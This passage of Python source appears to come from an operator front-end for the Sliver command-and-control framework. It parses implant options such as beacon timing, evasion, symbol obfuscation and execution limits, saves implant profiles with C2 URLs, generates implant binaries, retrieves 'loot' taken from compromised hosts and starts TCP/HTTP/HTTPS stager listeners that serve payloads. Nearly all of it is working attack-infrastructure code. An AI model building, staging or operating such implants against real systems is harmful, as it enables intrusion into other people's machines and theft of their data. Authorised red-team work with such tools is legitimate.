        elif tok in ("--seconds", "--beacon-interval", "-s"):
            i += 1
            if i < len(tokens):
                config["beacon_interval"] = _parse_duration(tokens[i])
        elif tok in ("--jitter", "--beacon-jitter", "-j"):
            i += 1
            if i < len(tokens):
                config["beacon_jitter"] = _parse_duration(tokens[i])
        elif tok == "--reconnect":
            i += 1
            if i < len(tokens):
                config["reconnect_interval"] = _parse_duration(tokens[i])
        elif tok == "--poll-timeout":
            i += 1
            if i < len(tokens):
                config["poll_timeout"] = _parse_duration(tokens[i])
        elif tok == "--max-errors":
            i += 1
            if i < len(tokens):
                config["max_errors"] = int(tokens[i])
        # Connection strategy
        elif tok in ("--strategy",):
            i += 1
            if i < len(tokens):
                config["connection_strategy"] = tokens[i]
        # Boolean flags
        elif tok in ("--skip-symbols", "-G"):
            config["obfuscate"] = False
            config["skip_symbols"] = True
        elif tok == "--debug":
            config["debug"] = True
        elif tok == "--evasion":
            config["evasion"] = True
        elif tok == "--run-at-load":
            config["run_at_load"] = True
        # Limits
        elif tok == "--limit-hostname":
            i += 1
            if i < len(tokens):
                config["limit_hostname"] = tokens[i]
        elif tok == "--limit-username":
            i += 1
            if i < len(tokens):
                config["limit_username"] = tokens[i]
        elif tok == "--limit-datetime":
            i += 1
            if i < len(tokens):
                config["limit_datetime"] = tokens[i]
        elif tok == "--limit-domainjoined":
            config["limit_domain_joined"] = True
        elif tok == "--limit-fileexists":
            i += 1
            if i < len(tokens):
                config["limit_file_exists"] = tokens[i]
        elif tok == "--limit-locale":
            i += 1
            if i < len(tokens):
                config["limit_locale"] = tokens[i]
        # Canaries
        elif tok in ("--canary", "-c"):
            i += 1
            if i < len(tokens):
                config["canaries"].append(tokens[i])
        # Name flag
        elif tok in ("--name", "-n"):
            i += 1
            if i < len(tokens):
                config["name"] = tokens[i]
        # Timeout
        elif tok in ("--timeout", "-t"):
            i += 1
            if i < len(tokens):
                config["timeout"] = _parse_duration(tokens[i])
        # Skip unknown flags
        elif tok.startswith("-"):
            # If next token doesn't start with -, it's probably a value
            if i + 1 < len(tokens) and not tokens[i + 1].startswith("-"):
                i += 1
        else:
            positional.append(tok)
        i += 1

    # Last positional argument is the profile name (if --name not used)
    if positional and not config["name"]:
        config["name"] = positional[-1]

    # If no C2 URLs, the command is incomplete but we still parse it
    return config


async def save_profile_raw(name: str, config_dict: dict) -> bool:
    """Create an implant profile using server-compatible proto definitions.

    Uses our own runtime-generated proto messages (sliver_proto module) that
    match the server's actual field numbers, then sends via raw gRPC channel.
    """
    if not _connected or _client is None:
        return False
    try:
        from .sliver_proto import ImplantProfile, ImplantConfig

        config = ImplantConfig()

        config.IsBeacon = config_dict.get("is_beacon", True)
        config.GOOS = config_dict.get("os", "windows")
        _arch = config_dict.get("arch", "amd64")
        _arch_map = {"x86": "386", "i386": "386", "i686": "386", "x64": "amd64", "x86_64": "amd64"}
        config.GOARCH = _arch_map.get(_arch, _arch)
        config.TemplateName = "sliver"
        config.Debug = config_dict.get("debug", False)
        config.Evasion = config_dict.get("evasion", False)
        config.ObfuscateSymbols = not config_dict.get("skip_symbols", False)
        config.MaxConnectionErrors = int(config_dict.get("max_errors", 1000))
        config.ReconnectInterval = int(config_dict.get("reconnect_interval", 60)) * 1_000_000_000
        config.BeaconInterval = int(config_dict.get("beacon_interval", 60)) * 1_000_000_000
        config.BeaconJitter = int(config_dict.get("beacon_jitter", 30)) * 1_000_000_000
        config.PollTimeout = int(config_dict.get("poll_timeout", 360)) * 1_000_000_000
        config.RunAtLoad = config_dict.get("run_at_load", False)

        fmt_val = config_dict.get("format", 2)
        if isinstance(fmt_val, str):
            fmt_map = {"Shared Library": 0, "Shellcode": 1, "Executable": 2, "Service": 3}
            fmt_val = fmt_map.get(fmt_val, 2)
        config.Format = fmt_val
        config.IsShellcode = (fmt_val == 1)
        config.IsSharedLib = (fmt_val == 0)
        config.IsService = (fmt_val == 3)

        config.LimitHostname = config_dict.get("limit_hostname", "")
        config.LimitUsername = config_dict.get("limit_username", "")
        config.LimitDatetime = config_dict.get("limit_datetime", "")
        config.LimitDomainJoined = config_dict.get("limit_domain_joined", False)
        config.LimitFileExists = config_dict.get("limit_file_exists", "")
        config.LimitLocale = config_dict.get("limit_locale", "")

        # ConnectionStrategy: server expects "" (sequential), "r" (random), "rd" (random domain)
        strategy = config_dict.get("connection_strategy", "")
        if strategy:
            # Normalize: user may type "s" for sequential (= empty), "r" for random, "rd" for random domain
            strategy_map = {"s": "", "sequential": "", "r": "r", "random": "r", "rd": "rd"}
            config.ConnectionStrategy = strategy_map.get(strategy.lower(), strategy)

        # C2 URLs — also set Include* transport flags based on URL scheme
        for i, url in enumerate(config_dict.get("c2_urls", [])):
            url = url.strip()
            if url:
                entry = config.C2.add()
                entry.Priority = i
                entry.URL = url
                # Set transport include flags (server requires these for implant generation)
                scheme = url.split("://")[0].lower() if "://" in url else ""
                if scheme == "mtls":
                    config.IncludeMTLS = True
                elif scheme in ("http", "https"):
                    config.IncludeHTTP = True
                elif scheme == "dns":
                    config.IncludeDNS = True
                elif scheme == "wg":
                    config.IncludeWG = True
                elif scheme == "namedpipe":
                    config.IncludeNamePipe = True
                elif scheme == "tcppivot":
                    config.IncludeTCP = True

        # HTTP C2 config name — server always looks this up during generation
        config.HTTPC2ConfigName = "default"

        # Default export symbols — required for shellcode/shared-lib generation.
        # The server stores exports as a comma-joined string; an empty repeated
        # field round-trips as [""] which bypasses the server's len==0 default.
        # These match the Sliver CLI defaults for Windows DLL/shellcode builds.
        config.exports.append("StartW")
        config.exports.append("VoidFunc")
        config.exports.append("DllInstall")
        config.exports.append("DllRegisterServer")
        config.exports.append("DllUnregisterServer")

        # Canary domains
        for domain in config_dict.get("canaries", []):
            if domain.strip():
                config.CanaryDomains.append(domain.strip())

        profile = ImplantProfile()
        profile.Name = name
        profile.Config.CopyFrom(config)

        # Log all config fields for debugging profile generation issues
        logger.info(
            "Profile '%s' config: GOOS=%s GOARCH=%s IsBeacon=%s Format=%s "
            "IsShellcode=%s IsSharedLib=%s IsService=%s TemplateName=%s "
            "ObfuscateSymbols=%s Debug=%s Evasion=%s RunAtLoad=%s "
            "HTTPC2ConfigName=%s ConnectionStrategy='%s' "
            "IncludeMTLS=%s IncludeHTTP=%s IncludeDNS=%s IncludeWG=%s "
            "C2=[%s] MaxConnectionErrors=%s ReconnectInterval=%s "
            "BeaconInterval=%s BeaconJitter=%s PollTimeout=%s",
            name, config.GOOS, config.GOARCH, config.IsBeacon, config.Format,
            config.IsShellcode, config.IsSharedLib, config.IsService,
            config.TemplateName, config.ObfuscateSymbols, config.Debug,
            config.Evasion, config.RunAtLoad,
            config.HTTPC2ConfigName, config.ConnectionStrategy,
            config.IncludeMTLS, config.IncludeHTTP, config.IncludeDNS,
            config.IncludeWG,
            ", ".join(e.URL for e in config.C2),
            config.MaxConnectionErrors, config.ReconnectInterval,
            config.BeaconInterval, config.BeaconJitter, config.PollTimeout,
        )

        # Raw gRPC call with server-compatible serializer
        raw_call = _client._channel.unary_unary(
            "/rpcpb.SliverRPC/SaveImplantProfile",
            request_serializer=ImplantProfile.SerializeToString,
            response_deserializer=lambda raw: raw,
        )
        await raw_call(profile, timeout=15)
        logger.info(f"Profile '{name}' saved via raw gRPC")
        return True
    except Exception as e:
        logger.error(f"Failed to save profile '{name}': {e}", exc_info=True)
        return False


async def delete_profile(name: str) -> bool:
    """Delete an implant profile from the Sliver server."""
    if not _connected or _client is None:
        return False
    try:
        await _client.delete_implant_profile(name)
        logger.info(f"Profile '{name}' deleted")
        return True
    except Exception as e:
        logger.error(f"Failed to delete profile '{name}': {e}")
        return False


async def generate_from_profile(profile_name: str) -> Optional[bytes]:
    """Generate an implant binary from a named profile.

    Uses raw gRPC with the server-compatible GenerateReq proto, then
    parses the response with the local proto (Generate response is just
    a File blob which hasn't changed between versions).
    """
    if not _connected or _client is None:
        return None
    try:
        from .sliver_proto import GenerateReq
        from sliver.pb.clientpb import client_pb2

        profiles = await _fetch_profiles_raw()
        profile = next((p for p in profiles if p.Name == profile_name), None)
        if profile is None:
            logger.error(f"Profile not found: {profile_name}")
            return None

        # Wrap config in GenerateReq (the RPC expects this, not raw config)
        req = GenerateReq()
        req.Config.CopyFrom(profile.Config)

        raw_call = _client._channel.unary_unary(
            "/rpcpb.SliverRPC/Generate",
            request_serializer=GenerateReq.SerializeToString,
            response_deserializer=lambda raw: raw,
        )
        raw_bytes = await raw_call(req, timeout=360)
        if not raw_bytes:
            return None

        # Parse Generate response with local proto (file data is a simple blob)
        generated = client_pb2.Generate()
        generated.ParseFromString(raw_bytes)
        return generated.File.Data
    except Exception as e:
        logger.error(f"Failed to generate implant from profile '{profile_name}': {e}")
        return None


_server_loot_first_seen: dict[str, str] = {}
"""In-memory cache of LootID -> timestamp, backed by server_loot_seen DB table."""

_host_uuid_map: dict[str, str] = {}
"""In-memory cache of HostUUID -> Hostname, refreshed on each loot poll."""


async def _fetch_host_map() -> dict[str, str]:
    """Fetch all hosts from Sliver and return a HostUUID -> Hostname map."""
    global _host_uuid_map
    if not _connected or _client is None:
        return _host_uuid_map
    try:
        from sliver.pb.commonpb import common_pb2
        from .sliver_proto import AllHosts as CompatAllHosts

        raw_call = _client._channel.unary_unary(
            "/rpcpb.SliverRPC/Hosts",
            request_serializer=common_pb2.Empty.SerializeToString,
            response_deserializer=lambda raw: raw,
        )
        raw_bytes = await raw_call(common_pb2.Empty(), timeout=10)
        if raw_bytes:
            wrapper = CompatAllHosts()
            wrapper.ParseFromString(raw_bytes)
            _host_uuid_map = {
                host.HostUUID: host.Hostname
                for host in wrapper.Hosts
                if host.HostUUID and host.Hostname
            }
    except Exception as e:
        logger.debug(f"Failed to fetch host map: {e}")
    return _host_uuid_map


def _get_first_seen(loot_id: str) -> str:
    """Get the first-seen timestamp for a server loot ID, persisting new ones to DB."""
    if loot_id in _server_loot_first_seen:
        return _server_loot_first_seen[loot_id]

    from .database import get_db, execute_write
    db = get_db()
    row = db.execute(
        "SELECT first_seen FROM server_loot_seen WHERE loot_id = ?", (loot_id,)
    ).fetchone()
    if row:
        _server_loot_first_seen[loot_id] = row["first_seen"]
        return row["first_seen"]

    # New loot — record first-seen timestamp
    from datetime import datetime, timezone
    now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S")
    try:
        execute_write(
            "INSERT OR IGNORE INTO server_loot_seen (loot_id, first_seen) VALUES (?, ?)",
            (loot_id, now),
        )
    except Exception:
        pass
    _server_loot_first_seen[loot_id] = now
    return now


async def server_loot_list() -> list[dict]:
    """Fetch all loot items from the Sliver server.

    Uses raw gRPC + server-compatible proto definitions to work around
    field number mismatches in sliver-py 0.0.19.

    Returns a list of dicts with keys matching the local loot table schema
    so they can be merged seamlessly in the results view.
    """
    if not _connected or _client is None:
        return []
    try:
        from sliver.pb.commonpb import common_pb2
        from .sliver_proto import AllLoot as CompatAllLoot

        # Fetch raw bytes from gRPC (bypass library's broken deserializer)
        raw_call = _client._channel.unary_unary(
            "/rpcpb.SliverRPC/LootAll",
            request_serializer=common_pb2.Empty.SerializeToString,
            response_deserializer=lambda raw: raw,
        )
        raw_bytes = await raw_call(common_pb2.Empty(), timeout=10)
        if not raw_bytes:
            return []

        # Parse with server-compatible proto (correct field numbers)
        wrapper = CompatAllLoot()
        wrapper.ParseFromString(raw_bytes)

        # Fetch host map to resolve OriginHostUUID -> Hostname
        host_map = await _fetch_host_map()

        items = []
        file_type_map = {0: "none", 1: "binary", 2: "text"}
        for loot in wrapper.Loot:
            file_name = loot.File.Name if loot.HasField("File") else ""
            file_size = loot.Size or (len(loot.File.Data) if loot.HasField("File") and loot.File.Data else 0)
            loot_id = loot.ID
            hostname = host_map.get(loot.OriginHostUUID, "") if loot.OriginHostUUID else ""
            items.append({
                "id": f"srv-{loot_id}",
                "loot_id": loot_id,
                "source": "server",
                "loot_type": "file",
                "name": loot.Name or file_name,
                "file_type": file_type_map.get(loot.FileType, "unknown"),
                "file_name": file_name,
                "size_bytes": file_size,
                "session_id": "",
                "operation_id": "",
                "action_id": "",
                "description": "",
                "file_path": "",
                "content": None,
                "remote_path": "",
                "collected_at": _get_first_seen(loot_id),
                "hostname": hostname,
            })
        return items
    except Exception as e:
        logger.error(f"Failed to fetch server loot: {e}")
        return []


async def server_loot_content(loot_id: str) -> Optional[dict]:
    """Fetch a single loot item's content from the Sliver server.

    Uses raw gRPC + server-compatible proto to work around field number
    mismatches in sliver-py 0.0.19.
    """
    if not _connected or _client is None:
        return None
    try:
        from .sliver_proto import Loot as CompatLoot

        # Build request with correct field numbers (ID=1 on the server)
        req = CompatLoot(ID=loot_id)

        raw_call = _client._channel.unary_unary(
            "/rpcpb.SliverRPC/LootContent",
            request_serializer=CompatLoot.SerializeToString,
            response_deserializer=lambda raw: raw,
        )
        raw_bytes = await raw_call(req, timeout=10)
        if not raw_bytes:
            return None

        result = CompatLoot()
        result.ParseFromString(raw_bytes)

        data = result.File.Data if result.HasField("File") else b""
        file_name = result.File.Name if result.HasField("File") else ""

        # Try to decode as text
        content = None
        if data:
            try:
                content = data.decode("utf-8", errors="replace")
            except Exception:
                content = "(binary file)"

        collected_at = _get_first_seen(loot_id)

        return {
            "id": f"srv-{result.ID}",
            "loot_id": result.ID,
            "source": "server",
            "loot_type": "file",
            "name": result.Name or file_name,
            "file_name": file_name,
            "size_bytes": result.Size or len(data),
            "content": content,
            "data": data,
            "session_id": "",
            "operation_id": "",
            "action_id": "",
            "description": "",
            "file_path": "",
            "remote_path": "",
            "collected_at": collected_at,
            "hostname": "",
        }
    except Exception as e:
        logger.error(f"Failed to fetch server loot content {loot_id}: {e}")
        return None


async def server_loot_add(name: str, data: bytes, is_text: bool = True) -> Optional[str]:
    """Add a loot item to the Sliver server.

    Uses raw gRPC + server-compatible proto to work around field number
    mismatches in sliver-py 0.0.19.

    Returns the server-assigned loot ID on success, or None on failure.
    """
    if not _connected or _client is None:
        return None
    try:
        from .sliver_proto import Loot as CompatLoot, LootFile

        file_obj = LootFile(Name=name, Data=data)
        loot = CompatLoot(
            Name=name,
            FileType=2 if is_text else 1,  # TEXT or BINARY
            File=file_obj,
        )

        raw_call = _client._channel.unary_unary(
            "/rpcpb.SliverRPC/LootAdd",
            request_serializer=CompatLoot.SerializeToString,
            response_deserializer=lambda raw: raw,
        )
        raw_bytes = await raw_call(loot, timeout=10)
        if raw_bytes:
            result = CompatLoot()
            result.ParseFromString(raw_bytes)
            return result.ID or None
        return None
    except Exception as e:
        logger.error(f"Failed to add loot to server: {e}")
        return None


async def start_stage_listener(protocol: str, host: str, port: int, stage_data: bytes) -> Optional[dict]:
    """Start a stage listener (TCP, HTTP, or HTTPS) with the given payload data."""
    if not _connected or _client is None:
        return None
    try:
        if protocol == "tcp":
            # TCP stagers expect a 4-byte little-endian size prefix before the payload
            import struct
            stage_data = struct.pack("<I", len(stage_data)) + stage_data
            job = await _client.start_tcp_stager_listener(host=host, port=port, data=stage_data)
        elif protocol == "http":
            job = await _client.start_http_stager_listener(host=host, port=port, data=stage_data)
        elif protocol == "https":
            job = await _client.start_https_stager_listener(host=host, port=port, data=stage_data)
        else:
            logger.error(f"Unknown stage listener protocol: {protocol}")
            return None

        return {"id": job.JobID, "type": f"stage-{protocol}", "host": host, "port": port}
    except Exception as e:
        logger.error(f"Failed to start {protocol} stage listener: {e}")
        return None
